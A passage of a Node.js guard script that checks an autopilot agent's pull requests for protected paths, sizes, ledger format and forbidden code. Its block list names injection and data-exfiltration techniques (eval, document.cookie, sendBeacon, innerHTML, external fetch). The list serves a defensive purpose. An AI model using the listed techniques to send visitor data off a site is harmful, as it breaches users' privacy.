#!/usr/bin/env node
/**
 * What an autopilot pull request may change (the rules are autopilot/CONSTITUTION.md; how it is used: docs/AUTOPILOT.md).
 *
 *   node scripts/autopilot-guard.cjs --base origin/main --head HEAD [--branch autopilot/2026-12-28-planner-first-screen] [--json]
 *   node scripts/autopilot-guard.cjs --self-test
 *
 * It reads two commits with git (merge-base, diff, cat-file) and judges the files' contents; it never runs code from the
 * pull request, so the merge workflow can run main's copy of it against a pull request's head. What is judged is what the
 * pull request adds: the difference from the merge base of --base and --head to --head.
 *
 * The branch comes from --branch, else GITHUB_HEAD_REF, else the checked-out branch. A branch that does not start with
 * autopilot/ passes without checks. Exit 0 when nothing is wrong, 1 on any violation, 2 on a usage or git error.
 *
 * Rewritten on December 26, 2026 with the autopilot. The lists, limits and patterns are the ones it had; the rules for
 * registering metrics and experiments went with the way of working they belonged to.
 */
'use strict';
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { execFileSync } = require('node:child_process');

/**
 * Paths an autopilot pull request may never add, change, delete or rename: the list behind autopilot/CONSTITUTION.md §6.
 * Only the owner changes it, in a pull request that is not on an autopilot/ branch. `**` matches across folders (and
 * `**` followed by a slash also matches no folder at all), `*` within one path segment. The privacy modules are
 * protected under every extension: webpack resolves .js and .mjs before .tsx and .ts, so a sibling such as
 * lib/analytics.js would otherwise replace lib/analytics.ts in the bundle.
 */
const PROTECTED = [
  // The data, and what was recorded about it
  'analysis/**', 'public/data/**', 'data/**', 'docs/evidence/**', 'docs/history/**', 'docs/REFRESH_*',
  // What is collected, and how it is cleaned
  'lib/analytics.*', 'lib/analytics-policy.*', 'lib/replay-policy.*', 'lib/event-policy.*', 'lib/data-fetch.*', 'lib/experiment-runtime.*', 'lib/experiments.*', 'lib/experiments/**', 'lib/chunk-reload.*',
  'components/SiteAnalytics.*', 'components/AnalyticsPreference.*', 'components/PageFeedback.*', 'components/SectionTracker.*', 'components/Experiment*',
  // The root layout renders the analytics tags, and UnitsProvider wraps them: an edit to either could drop them in
  // production only, which no check before the merge would see.
  'app/layout.*', 'components/UnitsProvider.*',
  'app/privacy/**', 'app/**/error.*', 'app/**/global-error.*', 'app/**/not-found.*',
  // Checks, tools and settings
  'scripts/**', '.github/**', '.claude/**', '**/package.json', 'package-lock.json', 'next.config.*', 'vercel.json', 'tsconfig.json', '.gitignore', '.npmrc', '.nvmrc', '.node-version',
  // Rules and records that are the owner's
  'CLAUDE.md', 'AGENTS.md', 'LICENSE*', 'autopilot/CONSTITUTION.md', 'autopilot/metrics.md', 'autopilot/queries/**',
  'docs/ANALYTICS.md', 'docs/AUTOPILOT.md', 'docs/OPERATIONS.md', 'docs/OWNER_DECISIONS.md', 'docs/PROJECT_HANDOFF.md',
];

/** The autopilot's own records. */
const LEDGER = 'autopilot/ledger.jsonl';
const RECORDS = [LEDGER, 'autopilot/backlog.md', 'autopilot/LEARNINGS.md', 'autopilot/pages.json'];

/**
 * The only places an autopilot pull request may touch at all. Anything else counts as protected too: every file at
 * the root, every dotfile in any folder (.env.production, .babelrc, .vercelignore) and any new top-level folder, because
 * Next.js and Vercel read such files at build time.
 */
const ALLOWED = ['app/**', 'components/**', 'lib/**', 'hooks/**', 'context/**', 'public/**', 'styles/**', 'docs/**/*.md', ...RECORDS];
/** Written for people and never built into the site: the only files whose added lines are not scanned. */
const PROSE = ['docs/**/*.md', ...RECORDS];

const BRANCH_PREFIX = 'autopilot/';
const BRANCH_NAME = /^autopilot\/(\d{4}-\d{2}-\d{2})-[a-z0-9]+(-[a-z0-9]+)*$/;
const BRANCH_MAX = 80;
const LIMITS = {
  files: 60, lines: 1500, ships: 5,
  binaryBytes: 600 * 1024, binaryTotalBytes: 2 * 1024 * 1024,
  textBytes: 200 * 1024, textTotalBytes: 1024 * 1024,
  lineLength: 3000, ledgerDateDays: 3, lookDays: [28, 90],
};

/** Page and route handlers (and the metadata routes behind /robots.txt, /sitemap.xml and the manifest): URLs are owner decisions. */
const ROUTE_FILE = /^app\/(?:.+\/)?(?:page|route)\.(?:tsx?|jsx?|mdx?)$|^app\/(?:robots|sitemap|manifest)\.(?:tsx?|jsx?)$/;
/** New JavaScript in site code: it is not type-checked (allowJs is false), and webpack prefers it to a .ts file of the same name. */
const SITE_JS = /^(?:app|components|lib|hooks|context|styles)\/.+\.(?:js|jsx|mjs|cjs)$/;
/**
 * The only binary files an autopilot pull request may add or change: under public/ (not public/data/), and the
 * Next.js metadata images under app/ (favicon.ico, icon, apple-icon, opengraph-image and twitter-image files). Every
 * other file must be UTF-8 text, and is scanned.
 */
const MEDIA_TYPES = ['png', 'jpg', 'jpeg', 'webp', 'avif', 'gif', 'ico', 'woff', 'woff2', 'ttf', 'otf', 'pdf', 'mp4', 'webm'];
const MEDIA = new RegExp(`\\.(?:${MEDIA_TYPES.join('|')})$`, 'i');
const METADATA_IMAGE = /^app\/(?:.+\/)?(?:favicon\.ico|(?:icon|apple-icon|opengraph-image|twitter-image)\d*\.(?:png|jpe?g|gif|ico))$/;
const binaryAllowedAt = (file) => (file.startsWith('public/') && !file.startsWith('public/data/')) || METADATA_IMAGE.test(file);
const SCRIPT_FILE = /\.(?:[cm]?[jt]sx?)$/i;
const MARKUP_FILE = /\.(?:html?|svg|xml)$/i;

// An absolute or protocol-relative address right after an opening quote: "https://…", '//…', `http://…`.
const EXTERNAL = String.raw`[\x60'"]\s*(?:https?:)?\/\/`;
const EXTERNAL_BARE = String.raw`[\x60'"]?\s*(?:https?:)?\/\/`;

/**
 * Code that could run third-party code, write browser storage, send data off the site, load something from another
 * host (external images, fonts and media reveal visitors' IP addresses) or show error UI. Each rule is
 * [name, pattern, pattern for .js/.ts files]: in script files tags are matched case-sensitively, so React components
 * such as <Link>, <Frame> or <Embed> are not mistaken for <link>, <frame> or <embed>.
 */
const FORBIDDEN = [
  ['<script', /<script\b/i, /<script\b/],
  ['next/script', /next\/script/i],
  ['dangerouslySetInnerHTML', /dangerouslySetInnerHTML/i],
  ['HTML injection (innerHTML, outerHTML, insertAdjacentHTML, document.write)', /\b(?:inner|outer)HTML\s*=|insertAdjacentHTML|document\s*\.\s*write/],
  ['eval(', /\beval\s*\(/],
  ['new Function(', /\bFunction\s*\(/],
  ['document.cookie', /document\s*(?:\.\s*cookie|\[\s*[\x60'"]cookie)|\bcookieStore\b/],
  ['browser storage (localStorage, sessionStorage, indexedDB)', /localStorage|sessionStorage|indexedDB/i],
  ['navigator.sendBeacon', /sendBeacon/i],
  ['XMLHttpRequest', /XMLHttpRequest/i],
  ['new WebSocket', /\bWebSocket\b/],
  ['EventSource(', /\bEventSource\b/],
  ['PostHog', /posthog/i],
  // In script files <object is a tag only when no type punctuation follows it (Array<object>, Map<object, …>).
  ['<iframe, <embed or <object', /<(?:iframe|frame|embed|object)\b/i, /<(?:iframe|frame|embed)\b|<object\b(?!\s*[,|&>)\]])/],
  ['<base', /<base\b/i, /<base\b/],
  // In script files only an address (after a quote, "(" or "="), so copy such as "needs JavaScript: …" is fine.
  ['javascript: URL', /javascript:/i, /[\x60'"(=]\s*javascript\s*:/i],
  ['fetch( of an absolute URL', new RegExp(String.raw`\b(?:fetch|Request)\s*\(\s*(?:new\s+URL\s*\(\s*)?${EXTERNAL}`, 'i')],
  ['import( of an http(s) URL', new RegExp(String.raw`\bimport\s*\(\s*(?:\/\*[\s\S]*?\*\/\s*)?${EXTERNAL}|\bfrom\s+${EXTERNAL}`, 'i')],
  ['src=/srcSet= of an absolute URL', new RegExp(String.raw`\b(?:src|poster|action|formaction|ping|background)\s*=\s*\{?\s*${EXTERNAL}|\b(?:image)?srcset\s*=\s*\{?\s*[\x60'"][^\x60'"]*?(?:https?:)?\/\/`, 'i')],
  // Lower case in script files, so the URL constructor is left to the address scan below (which knows the site's own host).
  ['url( of an absolute URL', new RegExp(String.raw`\burl\s*\(\s*${EXTERNAL_BARE}`, 'i'), new RegExp(String.raw`\burl\s*\(\s*${EXTERNAL_BARE}`)],
  ['@import of an http(s) URL', new RegExp(String.raw`@import\s+(?:url\s*\(\s*)?${EXTERNAL_BARE}`, 'i')],
  ['<link>/<image>/<use> of an absolute URL', new RegExp(String.raw`<(?:link|image|use|feimage)\b[^>]*\b(?:xlink:)?href\s*=\s*\{?\s*${EXTERNAL}`, 'i'), new RegExp(String.raw`<(?:link|image|use|feImage)\b[^>]*\b(?:xlink:)?href\s*=\s*\{?\s*${EXTERNAL}`)],
  ['RTCPeerConnection / WebTransport', /RTCPeerConnection|WebTransport/],
  ['service worker', /serviceWorker|importScripts/],
  ['a custom error boundary (error pages are the owner\'s; app/**/error.tsx is protected)', /\b(?:getDerivedStateFromError|componentDidCatch)\b/],
];
/** In HTML and SVG files only: inline event handlers run script without a <script> tag. */
const FORBIDDEN_MARKUP = [['inline event handler (onload=, onerror=, …)', /\bon[a-z]+\s*=/i]];

/**
 * Hosts an added address may name outside a link: the site itself, and identifiers that are never fetched
 * (the citation DOI, JSON-LD and SVG namespaces, the owner's repositories). An entry with a path matches that prefix.
 */
const URL_ALLOWED = ['splithappens.run', 'www.splithappens.run', 'doi.org', 'schema.org', 'www.w3.org', 'www.sitemaps.org', 'github.com/koolkam00/'];
// An address in code: after a quote, a space, a comma, "(" or "="; protocol-relative ones only right after a quote, "(" or "=".
const URL_IN_CODE = /(^|[\x60'"\s,(=])((?:https?:)?\/\/)([a-z0-9](?:[a-z0-9-]*[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]*[a-z0-9])?)*\.[a-z]{2,})(?::\d+)?(\/[^\s\x60'")]*)?/gi;
// Where an address is a destination or an identifier rather than something the page loads: href= (an <a> or a
// next/link <Link>); an href, url or link field of a list of links; the JSON-LD identifier fields license, sameAs,
// citation and @id; an XML namespace (xmlns:inkscape="http://…"). <link>, <use> and <image> hrefs have their own rule above.
const LINK_CONTEXT = /(?:\bhref\s*=\s*\{?\s*|\bxmlns(?::[\w-]+)?\s*=\s*|\b(?:href|url|link|license|sameAs|citation)\s*:\s*|[\x60'"]@id[\x60'"]\s*:\s*)$/i;
// An address whose host is computed (`https://${host}/…`, 'https://' + host): the address scan cannot read the host.
const COMPUTED_HOST = /([\x60'"])\s*(?:https?:)?\/\/(?:\$\{|\1\s*\+)/g;

/** Wording the site never uses (autopilot/CONSTITUTION.md §3), and release identifiers that never appear in visible copy. */
const BANNED = [
  ['"arithmetic"', /arithmetic/i],
  ['"the wall" (say "sustained slowdown")', /\bthe\s+wall\b(?![\s-]*clock)/i],
  ['"hit the wall"', /\bhit(s|ting)?\s+the\s+wall\b/i],
  ['"your chance" (shares are observed, never a chance)', /your\s+chance/i],
  // The tag itself; the prefix alone is how the data loaders check a release (release.tag.replace('private-export-', …)).
  ['"private-export-…" (release tags stay out of copy)', /private-export-\d/i],
  ['"20260912" (release tags stay out of copy)', /20260912/],
  ['"htw-db-…" (release tags stay out of copy)', /htw-db-\d/i],
  ['"20261016" (release tags stay out of copy)', /20261016/],
  ['"20261021" (release tags stay out of copy)', /20261021/],
  // In step with RELEASE_LABEL in scripts/lib/words.cjs, which the site's own checks read. A tag is matched with what
  // follows its prefix. The owner adds the labels of each new release (last on December 26, 2026).
  ['"master-2026…" (release tags stay out of copy)', /master-\d{8}/i],
  ['"20261103" (release tags stay out of copy)', /20261103/],
  ['"half-dataset-…" (release tags stay out of copy)', /half-dataset-\d/i],
  ['"half-snapshot-…" (release tags stay out of copy)', /half-snapshot-\d/i],
  ['"runner-links-…" (release tags stay out of copy)', /runner-links-\d/i],
  ['"person-ids-…" (release tags stay out of copy)', /person-ids-v?\d/i],
  ['"pace-notes-marathon-half-…" (release tags stay out of copy)', /pace-notes-marathon-half-\d/i],
  ['"pace-notes-CORE-…" (release tags stay out of copy)', /pace-notes-CORE-\d/i],
  ['"20261112" (release tags stay out of copy)', /20261112/],
  ['"20261113" (release tags stay out of copy)', /20261113/],
  ['"20261130" (release tags stay out of copy)', /20261130/],
  ['"20261223" (release tags stay out of copy)', /20261223/],
];

// ---------- Paths ----------

function globRegex(glob) {
  let source = '';
  for (let i = 0; i < glob.length; i += 1) {
    if (glob.startsWith('**/', i)) { source += '(?:[^/]+/)*'; i += 2; }
    else if (glob.startsWith('**', i)) { source += '.*'; i += 1; }
    else if (glob[i] === '*') source += '[^/]*';
    else source += glob[i].replace(/[.+?^${}()|[\]\\]/g, '\\$&');
  }
  return new RegExp(`^${source}$`);
}
const compile = (globs) => globs.map((glob) => [glob, globRegex(glob)]);
const PROTECTED_RE = compile(PROTECTED);
const ALLOWED_RE = compile(ALLOWED);
const PROSE_RE = compile(PROSE);
const matching = (list, file) => (list.find(([, re]) => re.test(file)) || [])[0] || null;
/** Why a path is off limits ("lib/analytics.* is protected"), or null. */
function protectedBy(file) {
  const glob = matching(PROTECTED_RE, file);
  if (glob) return `${glob} is protected`;
  if (file.split('/').some((segment) => segment.startsWith('.'))) return 'dotfiles are protected';
  return matching(ALLOWED_RE, file) ? null : `outside the folders an autopilot pull request may change (${ALLOWED.join(', ')})`;
}
const isProse = (file) => Boolean(matching(PROSE_RE, file));
/** Whether a file's added lines are read for forbidden code and wording. */
const isScanned = (file) => !isProse(file) && !protectedBy(file);

// ---------- Text ----------

const UTF8 = new TextDecoder('utf-8', { fatal: true });
/** The file's text, or null when it is not UTF-8 or holds a NUL byte. Decided here, not by git, so a .gitattributes file cannot hide a change. */
function textOf(data) {
  if (!data || data.includes(0)) return null;
  try { return UTF8.decode(data); } catch { return null; }
}
const linesOf = (text) => (text === null || text === '' ? [] : text.replace(/\n$/, '').split('\n'));
/** How often each line occurs, by its text without the spaces around it. */
function tally(lines) {
  const counts = new Map();
  for (const line of lines) { const key = line.trim(); if (key) counts.set(key, (counts.get(key) || 0) + 1); }
  return counts;
}
const take = (counts, key) => { const left = counts.get(key) || 0; if (left) counts.set(key, left - 1); return left > 0; };

/**
 * What a file adds and drops: the numbers of the lines it did not have before (a line that only moved within the file is
 * not new), and the text of the lines that are gone.
 */
function compare(before, after) {
  const old = tally(before), added = [];
  after.forEach((line, at) => { if (line.trim() && !take(old, line.trim())) added.push(at + 1); });
  const dropped = [];
  for (const [text, count] of old) for (let i = 0; i < count; i += 1) dropped.push(text);
  return { added, dropped };
}

/** Is position `at` inside a quoted string on its line? An odd number of one kind of quote before it says so. */
const inString = (text, at) => {
  const before = text.slice(text.lastIndexOf('\n', at - 1) + 1, at);
  return ["'", '"', '`'].some((quote) => before.split(quote).length % 2 === 0);
};
const blank = (text) => text.replace(/[^\n]/g, ' ');
/**
 * Comments blanked out (same length, so offsets still map to lines): addresses in comments are notes, not loads. A
 * comment marker inside a string ('/*', ' //') is code, and a line inside a JSDoc comment whose opening line is not
 * part of the change (" * see https://…") is still a comment.
 */
const blankComments = (text) => text
  .replace(/\/\*[\s\S]*?\*\/|<!--[\s\S]*?-->/g, (comment, at, all) => (inString(all, at) ? comment : blank(comment)))
  .replace(/(^|[\s;{}])(\/\/.*)$/gm, (match, before, comment, at, all) => (inString(all, at + before.length) ? match : before + blank(comment)))
  .replace(/^(\s*)(\*(?:\s(?:(?!\*\/).)*)?)(?=\*\/|$)/gm, (match, indent, comment) => indent + blank(comment));

function urlAllowed(host, rest) {
  // Compared with a trailing slash, so github.com/koolkam00 matches the entry github.com/koolkam00/ (and github.com/koolkam00x does not).
  const target = `${host.toLowerCase()}${rest || '/'}/`;
  return URL_ALLOWED.some((entry) => (entry.includes('/') ? target.startsWith(entry) : host.toLowerCase() === entry));
}
const linkContext = (text, at) => LINK_CONTEXT.test(text.slice(Math.max(0, at - 60), at));

/** The line an offset is on, counted from 1. */
const lineAt = (starts, offset) => { let low = 0, high = starts.length - 1; while (low < high) { const mid = (low + high + 1) >> 1; if (starts[mid] <= offset) low = mid; else high = mid - 1; } return low + 1; };

/**
 * Reads a whole file against the rules and reports what touches a line in `fresh` (the lines this pull request adds), so a
 * tag or call that spans several lines is judged as a whole even when only one of its lines is new.
 */
function scan(file, text, fresh, add) {
  if (!fresh.size) return;
  const starts = [0];
  for (let at = text.indexOf('\n'); at >= 0; at = text.indexOf('\n', at + 1)) starts.push(at + 1);
  const script = SCRIPT_FILE.test(file), reported = new Set();
  /** The first new line a match covers, or null. */
  const freshLine = (match) => {
    const last = lineAt(starts, match.index + Math.max(0, match[0].length - 1));
    for (let line = lineAt(starts, match.index); line <= last; line += 1) if (fresh.has(line)) return line;
    return null;
  };
  const report = (rule, name, match, message) => {
    const line = freshLine(match);
    if (line === null || reported.has(`${name}:${line}`)) return;
    reported.add(`${name}:${line}`);
    add(rule, file, line, message);
  };
  const patterns = [[FORBIDDEN, 'forbidden-pattern'], ...(MARKUP_FILE.test(file) ? [[FORBIDDEN_MARKUP, 'forbidden-pattern']] : []), [BANNED, 'banned-copy']];
  for (const [rules, rule] of patterns) for (const [name, pattern, scriptPattern] of rules) {
    const chosen = script && scriptPattern ? scriptPattern : pattern;
    for (const match of text.matchAll(new RegExp(chosen.source, chosen.flags.includes('g') ? chosen.flags : `${chosen.flags}g`))) report(rule, name, match, `${name}: "${match[0].replace(/\s+/g, ' ').slice(0, 60)}"`);
  }
  // Addresses on another host, wherever they are (constants, data, srcset lists, templates), unless they are a link's destination.
  const code = blankComments(text);
  for (const match of code.matchAll(URL_IN_CODE)) {
    const [, before, scheme, host, rest] = match, quote = /[\x60'"]/.test(before);
    if (scheme === '//' && !(quote || before === '(' || before === '=')) continue;
    if ((quote && linkContext(code, match.index)) || urlAllowed(host, rest)) continue;
    report('forbidden-pattern', host, match, `an address on another host (${host}) outside a link: pages may not load anything from another host (it reveals visitors' IP addresses); a link's address goes in href= or in a url/href/link field`);
  }
  for (const match of code.matchAll(COMPUTED_HOST)) {
    if (linkContext(code, match.index)) continue;
    report('forbidden-pattern', '(computed)', match, `an address whose host is computed ("${match[0].trim().slice(0, 30)}") outside a link: the guard cannot tell which host it loads from; write the address out in full`);
  }
}

// ---------- The ledger ----------

const DAY_MS = 86400000;
function validDate(value) {
  if (typeof value !== 'string' || !/^\d{4}-\d{2}-\d{2}$/.test(value)) return false;
  const date = new Date(`${value}T00:00:00Z`);
  return Number.isFinite(date.getTime()) && date.toISOString().slice(0, 10) === value;
}
const daysFrom = (from, to) => Math.round((Date.parse(`${to}T00:00:00Z`) - Date.parse(`${from}T00:00:00Z`)) / DAY_MS);
const LEDGER_ID = /^\d{4}-\d{2}-\d{2}-[a-z0-9]+(-[a-z0-9]+)*$/;
/** What each kind of line holds beside type, id and date: [field, the values it may have, or null for any plain text]. */
const LEDGER_LINES = {
  ship: [['what', null], ['why', ['broken', 'readers', 'judged', 'asked']], ['evidence', null]],
  verdict: [['verdict', ['keep', 'undo', 'unclear']], ['numbers', null]],
  revert: [['why', null]],
};
const parseLine = (line) => { try { const value = JSON.parse(line); return value && typeof value === 'object' && !Array.isArray(value) ? value : null; } catch { return null; } };

/**
 * The ledger only grows: main's copy is the start of the pull request's, byte for byte, and each new line is one JSON
 * object: `ship` (one improvement of this pull request), `verdict` (what became of a shipped one) or `revert` (one that
 * was taken back). A pull request that changes the site says in a `ship` line what each improvement is, or in a `revert`
 * line what it takes back.
 */
function ledgerProblems(before, after, { branchDate = null, changesSite = false } = {}) {
  const problems = [], say = (line, message) => problems.push({ line, message });
  const old = before ?? '';
  if (after === null) return before === null ? [] : [{ line: null, message: 'is missing; the ledger only grows' }];
  if (!after.startsWith(old) || (old && !old.endsWith('\n') && after.length > old.length && after[old.length] !== '\n')) return [{ line: null, message: "changes what main already has; the ledger only grows: keep main's lines exactly as they are and add new ones at the end" }];
  const known = new Set(old.split('\n').map(parseLine).filter(Boolean).map((entry) => entry.id));
  const first = old ? old.replace(/\n$/, '').split('\n').length + 1 : 1;
  let ships = 0, reverts = 0;
  const grown = after.slice(old.length);
  (old && !old.endsWith('\n') ? grown.slice(1) : grown).split('\n').forEach((text, at, all) => {
    const line = first + at;
    if (!text.trim()) { if (at < all.length - 1) say(line, 'is empty; one JSON object per line'); return; }
    const entry = parseLine(text);
    if (!entry) { say(line, 'is not one JSON object on one line'); return; }
    const fields = Object.hasOwn(LEDGER_LINES, entry.type) ? LEDGER_LINES[entry.type] : null;
    if (!fields) { say(line, `has type ${JSON.stringify(entry.type)}; it is one of ${Object.keys(LEDGER_LINES).join(', ')}`); return; }
    if (typeof entry.id !== 'string' || !LEDGER_ID.test(entry.id) || !validDate(entry.id.slice(0, 10))) say(line, `has id ${JSON.stringify(entry.id)}; an id is a real date and a few words in lower case, such as 2026-12-28-planner-first-screen`);
    if (!validDate(entry.date)) say(line, `has date ${JSON.stringify(entry.date)}; a date is written YYYY-MM-DD`);
    else if (branchDate && Math.abs(daysFrom(branchDate, entry.date)) > LIMITS.ledgerDateDays) say(line, `is dated ${entry.date}, more than ${LIMITS.ledgerDateDays} days from the branch's date`);
    for (const [field, values] of fields) {
      const value = entry[field];
      if (values ? !values.includes(value) : typeof value !== 'string' || !value.trim()) say(line, values ? `needs "${field}", one of ${values.join(', ')}` : `needs "${field}", in plain words`);
    }
    if (entry.type === 'ship') {
      ships += 1;
      if (known.has(entry.id)) say(line, `uses the id ${entry.id} again; every improvement has its own`);
      known.add(entry.id);
      if (!Array.isArray(entry.pages) || !entry.pages.length || !entry.pages.every((page) => typeof page === 'string' && /^(?:\*|\/(?:[a-z0-9_-]+\/)*(?:[a-z0-9_-]*|\*))$/.test(page))) say(line, 'needs "pages", the addresses it changes, such as ["/tools/plan"], ["/courses/*"] for every page under one, or ["*"] for the whole site');
      const away = validDate(entry.look) && validDate(entry.date) ? daysFrom(entry.date, entry.look) : null;
      if (entry.look !== null && !(away >= LIMITS.lookDays[0] && away <= LIMITS.lookDays[1])) say(line, `needs "look", the day to look at it again (${LIMITS.lookDays.join(' to ')} days after its date), or null when nobody has to`);
    } else if (!known.has(entry.id)) say(line, `is about ${entry.id}, which is not in the ledger`);
    else if (entry.type === 'revert') reverts += 1;
  });
  if (ships > LIMITS.ships) say(null, `has ${ships} new improvements; a pull request holds at most ${LIMITS.ships}`);
  if (changesSite && !ships && !reverts) say(null, 'says nothing about this change; add one "ship" line for each improvement, or a "revert" line for what it takes back');
  return problems;
}

// ---------- The check ----------

/**
 * Judges one pull request. `files` is what it changes, each { before, after, count }: the file on either side as
 * { path, mode, data } or null, and git's own count of its added and deleted lines (without one, the lines counted here).
 * Returns { ok, skipped, branch, files, changedLines, textBytes, binaryBytes, violations }; a violation is { rule, file, line, message }.
 */
function judge({ branch, files, ledger = { before: null, after: null } }) {
  const name = branch || '';
  const result = { ok: true, skipped: false, branch: name || null, files: files.length, changedLines: 0, textBytes: 0, binaryBytes: 0, violations: [], warnings: [] };
  if (!name.startsWith(BRANCH_PREFIX)) return { ...result, skipped: true };
  const add = (rule, file, line, message) => result.violations.push({ rule, file, line, message });
  const named = BRANCH_NAME.exec(name), branchDate = named && validDate(named[1]) ? named[1] : null;
  if (!branchDate || name.length > BRANCH_MAX) add('branch-name', null, null, `"${name}" must match autopilot/YYYY-MM-DD-slug (a real date; lower-case letters, digits and single hyphens) and be at most ${BRANCH_MAX} characters`);

  const toRead = [], leaving = new Map();
  for (const { before, after, count } of files) {
    const from = before && before.path, to = after && after.path, where = to || from;
    const verb = !before ? 'added' : !after ? 'deleted' : from !== to ? 'renamed' : 'changed';
    for (const file of new Set([from, to].filter(Boolean))) { const why = protectedBy(file); if (why) add('protected-path', file, null, `${verb}; ${why} (autopilot/CONSTITUTION.md §6)`); }
    if (from && from !== to && ROUTE_FILE.test(from)) add('route-deletion', from, null, to ? `renamed to ${to}; moving a page changes its URL (owner decision)` : 'deleted; removing a page removes its URL (owner decision)');
    if (to && from !== to && SITE_JS.test(to)) add('file-type', to, null, `${verb}; site code is TypeScript (.ts, .tsx): a JavaScript file is not type-checked and would replace a .ts or .tsx module of the same name`);
    if (after && ['120000', '160000'].includes(after.mode)) { add('file-type', to, null, after.mode === '120000' ? 'symbolic links are not allowed' : 'submodules are not allowed'); continue; }
    if (MEDIA.test(where)) {
      if (!binaryAllowedAt(where)) add('binary', where, null, 'images, fonts and media may change only under public/ (not public/data/), or as a Next.js icon or share image under app/ (favicon.ico, icon, apple-icon, opengraph-image, twitter-image)');
      if (after) {
        result.binaryBytes += after.data.length;
        if (after.data.length > LIMITS.binaryBytes) add('binary', to, null, `${Math.round(after.data.length / 1024)} KB; each binary file may be at most ${LIMITS.binaryBytes / 1024} KB`);
      }
      continue;
    }
    const text = after ? textOf(after.data) : null;
    if (after && text === null) { add('file-type', to, null, `is not UTF-8 text; only ${MEDIA_TYPES.join(', ')} files may be binary`); continue; }
    const lines = linesOf(text), { added, dropped } = compare(linesOf(before ? textOf(before.data) : null), lines);
    const bytes = added.reduce((sum, line) => sum + Buffer.byteLength(lines[line - 1]) + 1, 0);
    result.textBytes += bytes;
    if (where !== LEDGER) result.changedLines += count ?? added.length + dropped.length;
    if (bytes > LIMITS.textBytes) add('size', where, null, `adds ${Math.round(bytes / 1024)} KB of text; at most ${LIMITS.textBytes / 1024} KB per file`);
    // A line that left a file the guard reads and turns up in another is existing code that moved, not new code.
    if (from && isScanned(from)) for (const line of dropped) leaving.set(line, (leaving.get(line) || 0) + 1);
    if (!to || isProse(to)) continue;
    // A file that comes from where nothing is read (documents, or somewhere off limits) is read in full.
    toRead.push({ file: to, text, lines, added: from && from !== to && !isScanned(from) ? lines.map((_, at) => at + 1) : added, moves: !(from && from !== to && !isScanned(from)) });
  }
  for (const { file, text, lines, added, moves } of toRead) {
    const fresh = new Set(added.filter((line) => !(moves && take(leaving, lines[line - 1].trim()))));
    const long = file.startsWith('public/') ? undefined : added.find((line) => lines[line - 1].length > LIMITS.lineLength);
    if (long) add('size', file, long, `a line of ${lines[long - 1].length} characters; at most ${LIMITS.lineLength} (no minified or inlined blobs)`);
    scan(file, text, fresh, add);
  }
  if (result.binaryBytes > LIMITS.binaryTotalBytes) add('size', null, null, `binary files total ${(result.binaryBytes / 1024 / 1024).toFixed(2)} MB; at most ${LIMITS.binaryTotalBytes / 1024 / 1024} MB`);
  if (result.textBytes > LIMITS.textTotalBytes) add('size', null, null, `adds ${(result.textBytes / 1024 / 1024).toFixed(2)} MB of text; at most ${LIMITS.textTotalBytes / 1024 / 1024} MB`);
  if (files.length > LIMITS.files) add('size', null, null, `${files.length} changed files; at most ${LIMITS.files}`);
  if (result.changedLines > LIMITS.lines) add('size', null, null, `${result.changedLines} changed lines (added + deleted, not counting ${LEDGER}); at most ${LIMITS.lines}`);
  if (files.length && files.every(({ before, after }) => [before, after].every((side) => !side || RECORDS.includes(side.path)))) add('notes-only', null, null, 'changes nothing but the autopilot\'s own notes; a run that ships nothing opens no pull request for them (autopilot/CONSTITUTION.md §4.1)');
  const changesSite = files.some(({ before, after }) => [before, after].some((side) => side && !isProse(side.path)));
  for (const { line, message } of ledgerProblems(ledger.before, ledger.after, { branchDate, changesSite })) add('ledger', LEDGER, line, message);
  result.ok = result.violations.length === 0;
  return result;
}

// ---------- Reading the two commits ----------

class GitError extends Error {}
function git(cwd, args, { buffer = false, allowFail = false, input } = {}) {
  try {
    return execFileSync('git', ['--no-pager', '--literal-pathspecs', '-c', 'core.quotePath=false', ...args], { cwd, input, encoding: buffer ? null : 'utf8', maxBuffer: 512 * 1024 * 1024, stdio: ['pipe', 'pipe', 'pipe'] });
  } catch (error) {
    if (allowFail) return null;
    const stderr = error.stderr ? String(error.stderr).trim() : '';
    throw new GitError(`git ${args.join(' ')} failed: ${stderr.split('\n')[0] || `exit status ${error.status}`}`);
  }
}
/**
 * Every path that differs between two commits, as judge() reads it: `git diff --raw -z -M` with full blob ids and modes,
 * then all contents with one `git cat-file --batch`. A change of more than ten times the allowed files fails by its size
 * and its paths alone, so its contents are not read.
 */
function changedFiles(cwd, from, to) {
  const tokens = git(cwd, ['diff', '--raw', '-z', '-M', '--no-abbrev', '--no-ext-diff', '--no-textconv', from, to]).split('\0'), files = [];
  for (let i = 0; i < tokens.length; i += 1) {
    if (!tokens[i].startsWith(':')) continue;
    const [oldMode, newMode, oldSha, newSha, status] = tokens[i].slice(1).split(' ');
    const two = /^[RC]/.test(status), oldPath = tokens[i + 1], newPath = two ? tokens[i + 2] : oldPath;
    i += two ? 2 : 1;
    const side = (path, mode, sha) => ({ path, mode, sha, data: Buffer.alloc(0) });
    files.push({ before: status[0] === 'A' || status[0] === 'C' ? null : side(oldPath, oldMode, oldSha), after: status[0] === 'D' ? null : side(newPath, newMode, newSha) });
  }
  if (files.length > LIMITS.files * 10) return files;
  // "added TAB deleted TAB path", or with a rename "added TAB deleted TAB", old path, new path; "-" for a binary file.
  const counts = git(cwd, ['diff', '--numstat', '-z', '-M', '--no-ext-diff', '--no-textconv', from, to]).split('\0');
  for (let i = 0, at = 0; i < counts.length && at < files.length; i += 1, at += 1) {
    const [added, deleted, name] = counts[i].split('\t');
    if (name === '') i += 2;
    if (added !== '-') files[at].count = Number(added) + Number(deleted);
  }
  const wanted = files.flatMap(({ before, after }) => [before, after]).filter((one) => one && one.mode !== '160000');
  if (!wanted.length) return files;
  const out = git(cwd, ['cat-file', '--batch'], { buffer: true, input: `${wanted.map((one) => one.sha).join('\n')}\n` });
  let at = 0;
  for (const one of wanted) {
    const end = out.indexOf(10, at), [sha, type, size] = out.toString('latin1', at, end).split(' ');
    if (sha !== one.sha || type !== 'blob') throw new GitError(`git cat-file could not read ${one.path} (${one.sha})`);
    one.data = out.subarray(end + 1, end + 1 + Number(size));
    at = end + 1 + Number(size) + 1;
  }
  return files;
}
const showFile = (cwd, commit, file) => { const out = git(cwd, ['show', `${commit}:${file}`], { buffer: true, allowFail: true }); return out === null ? null : out.toString('utf8'); };

/** Checks what --head adds to --base. The result is judge()'s, with the commits it read. */
function check({ cwd = process.cwd(), base, head, branch } = {}) {
